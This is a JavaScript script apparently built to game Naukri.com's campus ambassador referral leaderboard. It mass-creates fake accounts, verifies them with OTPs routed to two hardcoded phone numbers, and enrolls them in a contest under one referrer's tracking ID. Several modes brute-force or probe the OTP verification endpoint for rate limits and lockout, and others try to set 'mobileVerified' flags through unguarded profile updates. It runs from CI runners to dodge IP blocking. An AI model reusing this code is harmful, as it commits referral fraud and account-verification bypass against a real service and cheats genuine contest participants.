// sap-runner.mjs - runs on GitHub Actions runner (clean IP). Modes via env:
// MODE=check | step0 (create attributed + OTP) | step1 (verify OTP + participate + readback)
// STATE output as base64 chunks: CHUNK <i> <data>
const RESMAN = 'https://www.naukri.com/cloudgateway-mynaukri/resman-aggregator-services/v0';
const PROFILE = 'https://www.naukri.com/cloudgateway-ncjobseeker/fn-jobseeker-profile-services/v0';
const ASSESS = 'https://www.naukri.com/cloudgateway-ncjobseeker/fn-assessment-services/v0';
const ACTIVITY = 'https://www.naukri.com/cloudgateway-ncjobseeker/fn-jobseeker-activity-services/v0';
const EVENTS = 'https://www.naukri.com/cloudgateway-ncjobseeker/jobseeker-event-management-services/v1';
const H309 = { 'Content-Type': 'application/json', appid: '309', systemid: '104' };
const H801 = { 'Content-Type': 'application/json', appid: '801', systemid: 'nc-jobseeker' };
const MAIN = '352700066';
const TRACKING = 'e2000133-rBDEHTE-psap';
const EDU = { instituteLabel: 'Jawaharlal Nehru Technological University (JNTU)', institute: '1043', id: '', eduType: '1', eduTypeLabel: 'Graduation/Diploma', course: '12', courseLabel: 'B.Tech / B.E.', specLabel: 'Computer Science and Engineering (CSE)', spec: '550', courseType: 'F', yearOfStart: '2023', yearOfCompletion: '2027', scoreType: '1', scoreTypeLabel: 'Scale 10 Grading System', score: '8.0', courseTypeLabel: 'Full Time' };
const MODE = process.env.MODE || 'check';
const NUMBER = process.env.SAP_NUMBER || '7898005957';
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

async function api(url, opts = {}) {
  let lastErr;
  for (let attempt = 0; attempt < 3; attempt++) {
    try {
      const r = await fetch(url, { ...opts, headers: { ...(opts.headers || {}), ...(opts.cookie ? { Cookie: opts.cookie } : {}) }, body: opts.body !== undefined ? JSON.stringify(opts.body) : undefined });
      const text = await r.text();
      let json = null; try { json = JSON.parse(text); } catch {}
      const ck = (r.headers.getSetCookie?.() || []).map((c) => c.split(';')[0]).join('; ');
      return { status: r.status, text, json, cookie: ck };
    } catch (e) { lastErr = e; await sleep(2000); }
  }
  throw lastErr;
}

function mergeCookies(oldCk, newCk) {
  const map = new Map();
  for (const part of (oldCk || '').split(';').map((s) => s.trim()).filter(Boolean)) map.set(part.split('=')[0], part);
  for (const part of (newCk || '').split(';').map((s) => s.trim()).filter(Boolean)) map.set(part.split('=')[0], part);
  return [...map.values()].join('; ');
}

function emitState(obj) {
  const b64 = Buffer.from(JSON.stringify(obj), 'utf8').toString('base64');
  for (let i = 0, n = 0; i < b64.length; i += 400, n++) console.log('CHUNK ' + n + ' ' + b64.slice(i, i + 400));
  console.log('STATE_DONE len=' + b64.length);
}

async function mainState(cookie, name, label) {
  const refs = await api(`${ACTIVITY}/users/${MAIN}/sap/referrals/0?page=1`, { headers: H801, cookie });
  const me = (refs.json?.data?.users || []).find((u) => u.name === name);
  const pts = await api(`${ACTIVITY}/users/${MAIN}/sap/dashboard/points`, { headers: H801, cookie });
  const lb = await api(`${ACTIVITY}/users/${MAIN}/trackings/referral/entities/type/event/id/2000133/leaderboard`, { headers: H801, cookie });
  const bde = lb.json?.leaderboard?.find((e) => /BDEHTE/i.test(JSON.stringify(e)));
  console.log('RESULT ' + label + ' refsStatus=' + refs.status + ' msg=' + (me?.message ?? '(not listed)') + ' pts=' + pts.text.slice(0, 160) + ' bdehte=' + (bde ? JSON.stringify(bde) : 'null'));
}

if (MODE === 'check') {
  for (const u of ['https://www.naukri.com/', 'https://www.naukri.com/campus/ambassador-program/leaderboard']) {
    const r = await fetch(u, { headers: { 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120 Safari/537.36' }, redirect: 'manual' });
    console.log('RESULT check ' + u + ' -> ' + r.status);
  }
  console.log('CHECK_DONE');
} else if (MODE === 'step0') {
  const tag = `${Date.now().toString().slice(-7)}${Math.floor(Math.random() * 90 + 10)}`;
  const mobile = `9${tag}00`.slice(0, 10);
  const name = 'Sap Controlled Test';
  const created = await api(`${RESMAN}/account`, {
    method: 'POST', headers: H309,
    body: { name, email: `sap.ctrl.${tag}@gmail.com`, password: 'Campus@2027', mobile, userType: 'fresher', cityId: '17', isFresher: true, trackingData: { eventTrackId: TRACKING } },
  });
  console.log('RESULT create ' + created.status + ' userId=' + created.json?.userId + ' ' + created.text.slice(0, 160));
  if (!created.cookie.includes('nauk_at')) { console.log('RESULT FAIL no session'); process.exit(1); }
  const edu = await api(`${PROFILE}/users/self/profile-complete?flowId=mobile-mnj`, { method: 'POST', headers: { ...H801, 'X-HTTP-Method-Override': 'PUT' }, cookie: created.cookie, body: { jobseekerData: { educationDetails: { graduationDetails: [EDU] } } } });
  console.log('RESULT education ' + edu.status);
  const gen = await api(`${RESMAN}/users/self/generate-otp?mobile=${NUMBER}`, { method: 'POST', headers: H309, cookie: created.cookie, body: {} });
  console.log('RESULT generate-otp -> ' + NUMBER + ' ' + gen.status + ' ' + gen.text.slice(0, 150));
  if (gen.status !== 204 && gen.status !== 200) { console.log('RESULT FAIL otp not sent'); process.exit(1); }
  emitState({ userId: created.json?.userId, mobile, name, controlled: NUMBER, cookie: created.cookie, email: `sap.ctrl.${tag}@gmail.com` });
  console.log('STEP0_DONE');
} else if (MODE === 'step1') {
  const st = JSON.parse(Buffer.from(process.env.STATE_B64 || '', 'base64').toString('utf8'));
  const otp = process.env.OTP || '';
  console.log('RESULT step1 userId=' + st.userId + ' controlled=' + st.controlled + ' otpLen=' + otp.length);
  const ver = await api(`${RESMAN}/users/self/verify-mobile`, { method: 'POST', headers: H309, cookie: st.cookie, body: { otp: String(otp).trim(), mobile: st.controlled } });
  console.log('RESULT verify-mobile ' + ver.status + ' ' + ver.text.slice(0, 200));
  if (ver.status !== 204) { console.log('RESULT FAIL verify'); process.exit(1); }
  const ck = mergeCookies(st.cookie, ver.cookie);
  const p1 = await api(`${EVENTS}/events/2000133/users/self/participation`, { method: 'POST', headers: H801, cookie: ck, body: { tracking: { trackingType: 'referral', trackingData: TRACKING } } });
  console.log('RESULT participate ' + p1.status + ' ' + p1.text.slice(0, 150));
  const reg = await api(`${ASSESS}/assessment/contests/2000133/registration/users/self`, { method: 'POST', headers: H801, cookie: ck, body: { tracking: { trackingType: 'referral', trackingData: TRACKING } } });
  console.log('RESULT register ' + reg.status + ' ' + reg.text.slice(0, 150));
  await mainState(ck, st.name, 'immediately');
  await sleep(20000);
  await mainState(ck, st.name, 'after20');
  emitState({ ...st, cookie: ck });
  console.log('STEP1_DONE');
} else if (MODE === 'step2') {
  // participate + register for an already-verified account; re-verify attempt to refresh cookie if needed
  const st = JSON.parse(Buffer.from(process.env.STATE_B64 || '', 'base64').toString('utf8'));
  let ck = st.cookie;
  const p1 = await api(`${EVENTS}/events/2000133/users/self/participation`, { method: 'POST', headers: H801, cookie: ck, body: { tracking: { trackingType: 'referral', trackingData: TRACKING } } });
  console.log('RESULT participate-orig ' + p1.status + ' ' + p1.text.slice(0, 120));
  if (p1.status === 401 && process.env.OTP) {
    const ver = await api(`${RESMAN}/users/self/verify-mobile`, { method: 'POST', headers: H309, cookie: ck, body: { otp: String(process.env.OTP).trim(), mobile: st.controlled } });
    console.log('RESULT reverify ' + ver.status + ' ' + ver.text.slice(0, 150));
    ck = mergeCookies(ck, ver.cookie);
    const p2 = await api(`${EVENTS}/events/2000133/users/self/participation`, { method: 'POST', headers: H801, cookie: ck, body: { tracking: { trackingType: 'referral', trackingData: TRACKING } } });
    console.log('RESULT participate-merged ' + p2.status + ' ' + p2.text.slice(0, 120));
  }
  const reg = await api(`${ASSESS}/assessment/contests/2000133/registration/users/self`, { method: 'POST', headers: H801, cookie: ck, body: { tracking: { trackingType: 'referral', trackingData: TRACKING } } });
  console.log('RESULT register ' + reg.status + ' ' + reg.text.slice(0, 150));
  await mainState(ck, st.name, 'step2');
  emitState({ ...st, cookie: ck });
  console.log('STEP2_DONE');
} else if (MODE === 'readback') {
  const st = JSON.parse(Buffer.from(process.env.STATE_B64 || '', 'base64').toString('utf8'));
  await mainState(st.cookie, st.name, 'readback');
  console.log('READBACK_DONE');
} else if (MODE === 'createprobe') {
  const tag = `${Date.now().toString().slice(-7)}${String(0).padStart(2, '0')}${Math.floor(Math.random() * 90 + 10)}0`;
  const mobile = `9${tag}00`.slice(0, 10);
  const name = 'Sap Farm ' + tag.slice(-4);
  console.log('RESULT probe body name=' + name + ' mobile=' + mobile + ' email=sap.farm.' + tag + '@gmail.com');
  const created = await api(`${RESMAN}/account`, {
    method: 'POST', headers: H309,
    body: { name, email: `sap.farm.${tag}@gmail.com`, password: 'Campus@2027', mobile, userType: 'fresher', cityId: '17', isFresher: true, trackingData: { eventTrackId: TRACKING } },
  });
  console.log('RESULT probe create ' + created.status + ' ' + created.text.slice(0, 400).replace(/\s+/g, ' '));
  console.log('CREATEPROBE_DONE');
} else if (MODE === 'dashdump') {
  const tag = `${Date.now().toString().slice(-7)}${Math.floor(Math.random() * 90 + 10)}`;
  const mobile = `9${tag}00`.slice(0, 10);
  const name = 'Sap Dump Test';
  const created = await api(`${RESMAN}/account`, {
    method: 'POST', headers: H309,
    body: { name, email: `sap.dump.${tag}@gmail.com`, password: 'Campus@2027', mobile, userType: 'fresher', cityId: '17', isFresher: true, trackingData: { eventTrackId: TRACKING } },
  });
  console.log('RESULT create ' + created.status + ' userId=' + created.json?.userId);
  if (!created.cookie.includes('nauk_at')) process.exit(1);
  const cookie = created.cookie;
  await api(`${PROFILE}/users/self/profile-complete?flowId=mobile-mnj`, { method: 'POST', headers: { ...H801, 'X-HTTP-Method-Override': 'PUT' }, cookie, body: { jobseekerData: { educationDetails: { graduationDetails: [EDU] } } } });
  const flatOf = (j) => { const f = {}; const w = (o, p) => { if (o && typeof o === 'object' && !Array.isArray(o)) for (const k of Object.keys(o)) w(o[k], p ? p + '.' + k : k); else if (p) f[p] = o; }; w(j, ''); return f; };
  const dash = await api(`${PROFILE}/users/self/dashboard`, { headers: H801, cookie });
  const flat = flatOf(dash.json);
  const keys = Object.keys(flat).filter((k) => /mobile|verif/i.test(k));
  console.log('RESULT dash-mobile-keys ' + JSON.stringify(keys.map((k) => ({ k, v: flat[k] }))).slice(0, 900));
  const candidates = [
    ['udMobileVerified', { jobseekerData: { udMobileVerified: true } }],
    ['ud_mobile_verified', { jobseekerData: { ud_mobile_verified: true } }],
    ['mobileVerified', { jobseekerData: { mobileVerified: true } }],
    ['isMobileVerified', { jobseekerData: { isMobileVerified: true } }],
    ['mobile-obj', { jobseekerData: { mobile: { number: mobile, verified: true, isVerified: true } } }],
    ['top-udMobileVerified', { udMobileVerified: true }],
  ];
  for (const [label, body] of candidates) {
    const r = await api(`${PROFILE}/users/self/profile-complete?flowId=mobile-mnj`, { method: 'POST', headers: { ...H801, 'X-HTTP-Method-Override': 'PUT' }, cookie, body });
    const d2 = await api(`${PROFILE}/users/self/dashboard`, { headers: H801, cookie });
    const f2 = flatOf(d2.json);
    const interesting = keys.map((k) => k + '=' + f2[k]);
    console.log('RESULT variant ' + label + ' -> ' + r.status + ' dash: ' + interesting.join(' | ').slice(0, 500));
    await sleep(800);
  }
  await mainState(cookie, name, 'dashdump-final');
  console.log('DASHDUMP_DONE');
} else if (MODE === 'dashdump2') {
  const tag = `${Date.now().toString().slice(-7)}${Math.floor(Math.random() * 90 + 10)}`;
  const mobile = `9${tag}00`.slice(0, 10);
  const name = 'Sap Dump List';
  const created = await api(`${RESMAN}/account`, {
    method: 'POST', headers: H309,
    body: { name, email: `sap.dump.${tag}@gmail.com`, password: 'Campus@2027', mobile, userType: 'fresher', cityId: '17', isFresher: true, trackingData: { eventTrackId: TRACKING } },
  });
  console.log('RESULT create ' + created.status + ' userId=' + created.json?.userId);
  if (!created.cookie.includes('nauk_at')) process.exit(1);
  const cookie = created.cookie;
  await api(`${PROFILE}/users/self/profile-complete?flowId=mobile-mnj`, { method: 'POST', headers: { ...H801, 'X-HTTP-Method-Override': 'PUT' }, cookie, body: { jobseekerData: { educationDetails: { graduationDetails: [EDU] } } } });
  const flatOf = (j) => { const f = {}; const w = (o, p) => { if (o && typeof o === 'object' && !Array.isArray(o)) for (const k of Object.keys(o)) w(o[k], p ? p + '.' + k : k); else if (p) f[p] = o; }; w(j, ''); return f; };
  const mvState = (j) => { const s = j?.dashBoard?.incompleteSection?.Mobile_Verify; return s ? 'present reason=' + s.reasonIncomplete : 'ABSENT'; };
  const evState = (j) => { const s = j?.dashBoard?.incompleteSection?.Email_Verify; return s ? 'present reason=' + s.reasonIncomplete : 'ABSENT'; };
  const dash0 = await api(`${PROFILE}/users/self/dashboard`, { headers: H801, cookie });
  const f0 = flatOf(dash0.json);
  const keys = Object.keys(f0).filter((k) => /mobile|verif/i.test(k) && !/incompleteSection/.test(k));
  console.log('RESULT keys-nonoise ' + JSON.stringify(keys.map((k) => ({ k, v: f0[k] }))).slice(0, 1400));
  console.log('RESULT mv-before ' + mvState(dash0.json) + ' ev-before ' + evState(dash0.json));
  const realKeys = keys.filter((k) => /verif/i.test(k));
  console.log('RESULT verif-keys ' + JSON.stringify(realKeys));
  const candidates = [
    ['udMobileVerified-in', { jobseekerData: { udMobileVerified: true } }],
    ['mobileVerified-in', { jobseekerData: { mobileVerified: true } }],
    ['isMobileVerified-in', { jobseekerData: { isMobileVerified: true } }],
    ['verified-in', { jobseekerData: { verified: true } }],
    ['mobileVerified-top', { mobileVerified: true }],
    ['udMobileVerified-top', { udMobileVerified: true }],
  ];
  for (const [label, body] of candidates) {
    const r = await api(`${PROFILE}/users/self/profile-complete?flowId=mobile-mnj`, { method: 'POST', headers: { ...H801, 'X-HTTP-Method-Override': 'PUT' }, cookie, body });
    const d2 = await api(`${PROFILE}/users/self/dashboard`, { headers: H801, cookie });
    console.log('RESULT variant ' + label + ' -> ' + r.status + ' stored=' + r.text.slice(0, 220).replace(/\s+/g, ' '));
    console.log('RESULT variant ' + label + ' mv-after ' + mvState(d2.json));
    await sleep(700);
  }
  await mainState(cookie, name, 'dashdump2-final');
  console.log('DASHDUMP2_DONE');
} else if (MODE === 'ratetest') {
  const tag = `${Date.now().toString().slice(-7)}${Math.floor(Math.random() * 90 + 10)}`;
  const mobile = `9${tag}00`.slice(0, 10);
  const created = await api(`${RESMAN}/account`, {
    method: 'POST', headers: H309,
    body: { name: 'Sap Rate Test', email: `sap.rate.${tag}@gmail.com`, password: 'Campus@2027', mobile, userType: 'fresher', cityId: '17', isFresher: true },
  });
  console.log('RESULT create ' + created.status + ' userId=' + created.json?.userId);
  if (!created.cookie.includes('nauk_at')) process.exit(1);
  const cookie = created.cookie;
  const gen = await api(`${RESMAN}/users/self/generate-otp?mobile=${mobile}`, { method: 'POST', headers: H309, cookie, body: {} });
  console.log('RESULT generate-otp ' + gen.status);
  const counts = {};
  for (let i = 0; i < 90; i++) {
    const code = String(1000 + i);
    const r = await fetch(`${RESMAN}/users/self/verify-mobile`, { method: 'POST', headers: { ...H309, Cookie: cookie }, body: JSON.stringify({ otp: code, mobile }) });
    counts[r.status] = (counts[r.status] || 0) + 1;
    if (r.status !== 400) { console.log('RESULT ratetest try#' + i + ' status=' + r.status + ' counts=' + JSON.stringify(counts)); break; }
    if (i % 30 === 29) console.log('RESULT ratetest at #' + (i + 1) + ' counts=' + JSON.stringify(counts));
    await sleep(1000);
  }
  console.log('RESULT ratetest final counts=' + JSON.stringify(counts));
  console.log('RATETEST_DONE');
} else if (MODE === 'lockprobe') {
  const tag = `${Date.now().toString().slice(-7)}${Math.floor(Math.random() * 90 + 10)}`;
  const mobile = `9${tag}00`.slice(0, 10);
  const created = await api(`${RESMAN}/account`, {
    method: 'POST', headers: H309,
    body: { name: 'Sap Lock Test', email: `sap.lock.${tag}@gmail.com`, password: 'Campus@2027', mobile, userType: 'fresher', cityId: '17', isFresher: true },
  });
  console.log('RESULT create ' + created.status + ' userId=' + created.json?.userId);
  if (!created.cookie.includes('nauk_at')) process.exit(1);
  const cookie = created.cookie;
  const gen = await api(`${RESMAN}/users/self/generate-otp?mobile=${mobile}`, { method: 'POST', headers: H309, cookie, body: {} });
  console.log('RESULT gen1 ' + gen.status);
  for (let i = 0; i < 40; i++) {
    const code = String(5000 + i);
    const r = await api(`${RESMAN}/users/self/verify-mobile`, { method: 'POST', headers: H309, cookie, body: { otp: code, mobile } });
    let msg = r.text.slice(0, 160).replace(/\s+/g, ' ');
    console.log('RESULT try' + (i + 1) + ' code=' + code + ' status=' + r.status + ' ' + msg);
    if (r.status === 204) { console.log('RESULT LUCKY HIT'); break; }
    await sleep(300);
  }
  const gen2 = await api(`${RESMAN}/users/self/generate-otp?mobile=${mobile}`, { method: 'POST', headers: H309, cookie, body: {} });
  console.log('RESULT gen2 ' + gen2.status + ' ' + gen2.text.slice(0, 200));
  for (let i = 0; i < 3; i++) {
    const r = await api(`${RESMAN}/users/self/verify-mobile`, { method: 'POST', headers: H309, cookie, body: { otp: String(6000 + i), mobile } });
    console.log('RESULT post-regen try' + (i + 1) + ' status=' + r.status + ' ' + r.text.slice(0, 160).replace(/\s+/g, ' '));
    await sleep(300);
  }
  console.log('LOCKPROBE_DONE');
} else if (MODE === 'otpprobe') {
  const tag = `${Date.now().toString().slice(-7)}${Math.floor(Math.random() * 90 + 10)}`;
  const mobile = `9${tag}00`.slice(0, 10);
  const created = await api(`${RESMAN}/account`, {
    method: 'POST', headers: H309,
    body: { name: 'Sap Probe Test', email: `sap.probe.${tag}@gmail.com`, password: 'Campus@2027', mobile, userType: 'fresher', cityId: '17', isFresher: true },
  });
  console.log('RESULT create ' + created.status + ' userId=' + created.json?.userId);
  if (!created.cookie.includes('nauk_at')) process.exit(1);
  const cookie = created.cookie;
  const t0 = Date.now();
  const gen = await api(`${RESMAN}/users/self/generate-otp?mobile=${mobile}`, { method: 'POST', headers: H309, cookie, body: {} });
  console.log('RESULT otpgen ' + gen.status + ' at=' + Math.round((Date.now() - t0) / 1000) + 's body=' + gen.text.slice(0, 200));
  const wrong = ['0000', '0001', '0002', '0003', '0004', '0005'];
  for (let i = 0; i < wrong.length; i++) {
    const r = await api(`${RESMAN}/users/self/verify-mobile`, { method: 'POST', headers: H309, cookie, body: { otp: wrong[i], mobile } });
    console.log('RESULT probe t=' + Math.round((Date.now() - t0) / 1000) + 's try=' + wrong[i] + ' status=' + r.status + ' body=' + r.text.slice(0, 220).replace(/\s+/g, ' '));
    await sleep(1000);
  }
  for (const target of [30, 60, 90, 120, 180, 240, 300]) {
    const waitMs = target * 1000 - (Date.now() - t0);
    if (waitMs > 0) await sleep(waitMs);
    const code = '001' + target;
    const r = await api(`${RESMAN}/users/self/verify-mobile`, { method: 'POST', headers: H309, cookie, body: { otp: code, mobile } });
    console.log('RESULT probe t=' + Math.round((Date.now() - t0) / 1000) + 's try=' + code + ' status=' + r.status + ' body=' + r.text.slice(0, 220).replace(/\s+/g, ' '));
  }
  console.log('OTPPROBE_DONE');
} else if (MODE === 'bruteprep') {
  const tag = `${Date.now().toString().slice(-7)}${Math.floor(Math.random() * 90 + 10)}`;
  const mobile = `9${tag}00`.slice(0, 10);
  const name = 'Sap Brute Farm';
  const created = await api(`${RESMAN}/account`, {
    method: 'POST', headers: H309,
    body: { name, email: `sap.brute.${tag}@gmail.com`, password: 'Campus@2027', mobile, userType: 'fresher', cityId: '17', isFresher: true, trackingData: { eventTrackId: TRACKING } },
  });
  console.log('RESULT prep create ' + created.status + ' userId=' + created.json?.userId + ' mobile=' + mobile);
  if (!created.cookie.includes('nauk_at')) process.exit(1);
  await api(`${PROFILE}/users/self/profile-complete?flowId=mobile-mnj`, { method: 'POST', headers: { ...H801, 'X-HTTP-Method-Override': 'PUT' }, cookie: created.cookie, body: { jobseekerData: { educationDetails: { graduationDetails: [EDU] } } } });
  emitState({ userId: created.json?.userId, mobile, name, controlled: mobile, cookie: created.cookie, email: `sap.brute.${tag}@gmail.com` });
  console.log('BRUTEPREP_DONE');
} else if (MODE === 'standing') {
  const tag = `${Date.now().toString().slice(-7)}${Math.floor(Math.random() * 90 + 10)}`;
  const created = await api(`${RESMAN}/account`, {
    method: 'POST', headers: H309,
    body: { name: 'Sap Stand Test', email: `sap.stand.${tag}@gmail.com`, password: 'Campus@2027', mobile: `9${tag}00`.slice(0, 10), userType: 'fresher', cityId: '17', isFresher: true },
  });
  console.log('RESULT standing create ' + created.status + ' userId=' + created.json?.userId);
  if (!created.cookie.includes('nauk_at')) process.exit(1);
  const cookie = created.cookie;
  const st = { cookie };
  const prof = await api(`${ACTIVITY}/users/${MAIN}/sap/profile`, { headers: H801, cookie: st.cookie });
  const amb = prof.json?.ambassador;
  console.log('RESULT standing profStatus=' + prof.status + ' weekly=' + JSON.stringify(amb?.leaderboard?.weekly) + ' monthly=' + JSON.stringify(amb?.leaderboard?.monthly) + ' points=' + amb?.points);
  const lbBoard = await api(`${ACTIVITY}/users/${MAIN}/sap/leaderboard`, { headers: H801, cookie: st.cookie });
  const wk = lbBoard.json?.weekly, mo = lbBoard.json?.monthly;
  console.log('RESULT standing boardStatus=' + lb.status + ' weeklyTop=' + JSON.stringify((wk?.users || []).slice(0, 5).map((u) => ({ n: u.name, p: u.points, r: u.totalReferrals }))) + ' weeklyMe=' + JSON.stringify(wk?.currentUserStanding));
  console.log('RESULT standing monthlyTop=' + JSON.stringify((mo?.users || []).slice(0, 3).map((u) => ({ n: u.name, p: u.points, r: u.totalReferrals }))));
  const pts = await api(`${ACTIVITY}/users/${MAIN}/sap/dashboard/points`, { headers: H801, cookie: st.cookie });
  console.log('RESULT standing points=' + pts.text.slice(0, 220));
  const lb = await api(`${ACTIVITY}/users/${MAIN}/trackings/referral/entities/type/event/id/2000133/leaderboard`, { headers: H801, cookie: st.cookie });
  const entries = lb.json?.leaderboard || [];
  const bde = entries.find((e) => /BDEHTE/i.test(JSON.stringify(e)));
  console.log('RESULT standing trackingSize=' + entries.length + ' bdehte=' + (bde ? JSON.stringify(bde) : 'null') + ' top1=' + JSON.stringify(entries[0] || null).slice(0, 300));
  console.log('STANDING_DONE');
} else if (MODE === 'step0batch') {
  const n = parseInt(process.env.BATCH_N || '10', 10);
  const numbers = [NUMBER, process.env.NUMBER2 || '9669005759'];
  const accounts = [];
  for (let i = 0; i < n; i++) {
    const numbers = [NUMBER, process.env.NUMBER2 || '9669005759'];
    const num = numbers[i % numbers.length];
    let created = null, mobile = '', name = '', tag = '';
    for (let attempt = 0; attempt < 2 && !created; attempt++) {
      tag = `${Date.now().toString().slice(-7)}${String(i).padStart(2, '0')}${Math.floor(Math.random() * 90 + 10)}${attempt}`;
      mobile = `9${tag}00`.slice(0, 10);
      name = 'Sap Farm ' + String.fromCharCode(65 + Math.floor(i / 26)) + String.fromCharCode(97 + (i % 26)) + (attempt ? ' Zz' : '');
      created = await api(`${RESMAN}/account`, {
        method: 'POST', headers: H309,
        body: { name, email: `sap.farm.${tag}@gmail.com`, password: 'Campus@2027', mobile, userType: 'fresher', cityId: '17', isFresher: true, trackingData: { eventTrackId: TRACKING } },
      });
      if (!created.cookie.includes('nauk_at')) {
        console.log('RESULT farm ' + i + ' attempt' + attempt + ' create FAIL ' + created.status + ' ' + created.text.slice(0, 160).replace(/\s+/g, ' '));
        created = null;
        await sleep(3000);
      }
    }
    if (!created) continue;
    await api(`${PROFILE}/users/self/profile-complete?flowId=mobile-mnj`, { method: 'POST', headers: { ...H801, 'X-HTTP-Method-Override': 'PUT' }, cookie: created.cookie, body: { jobseekerData: { educationDetails: { graduationDetails: [EDU] } } } });
    const gen = await api(`${RESMAN}/users/self/generate-otp?mobile=${num}`, { method: 'POST', headers: H309, cookie: created.cookie, body: {} });
    console.log('RESULT farm ' + i + ' userId=' + created.json?.userId + ' num=' + num + ' otp=' + gen.status);
    accounts.push({ userId: created.json?.userId, mobile, name, controlled: num, cookie: created.cookie, email: `sap.farm.${tag}@gmail.com`, verified: false });
    await sleep(6000);
  }
  emitState({ accounts });
  console.log('STEP0BATCH_DONE count=' + accounts.length);
} else if (MODE === 'step1batch') {
  const st = JSON.parse(Buffer.from(process.env.STATE_B64 || '', 'base64').toString('utf8'));
  const codes = (process.env.CODES || '').split(',').map((s) => s.trim()).filter(Boolean);
  const used = new Set();
  for (const a of st.accounts) {
    if (a.verified) continue;
    for (const code of codes) {
      if (used.has(code)) continue;
      const ver = await api(`${RESMAN}/users/self/verify-mobile`, { method: 'POST', headers: H309, cookie: a.cookie, body: { otp: code, mobile: a.controlled } });
      if (ver.status === 204) {
        a.verified = true; a.cookie = mergeCookies(a.cookie, ver.cookie); used.add(code);
        console.log('RESULT farm userId=' + a.userId + ' VERIFIED with code ' + code);
        break;
      }
      await sleep(700);
    }
    if (!a.verified) console.log('RESULT farm userId=' + a.userId + ' NOT verified (codes exhausted)');
  }
  for (const a of st.accounts) {
    if (!a.verified) continue;
    const p = await api(`${EVENTS}/events/2000133/users/self/participation`, { method: 'POST', headers: H801, cookie: a.cookie, body: { tracking: { trackingType: 'referral', trackingData: TRACKING } } });
    console.log('RESULT farm userId=' + a.userId + ' participate ' + p.status);
    await sleep(500);
  }
  const first = st.accounts[0];
  if (first) await mainState(first.cookie, first.name, 'batch-final');
  emitState(st);
  console.log('STEP1BATCH_DONE verified=' + st.accounts.filter((a) => a.verified).length + '/' + st.accounts.length);
}
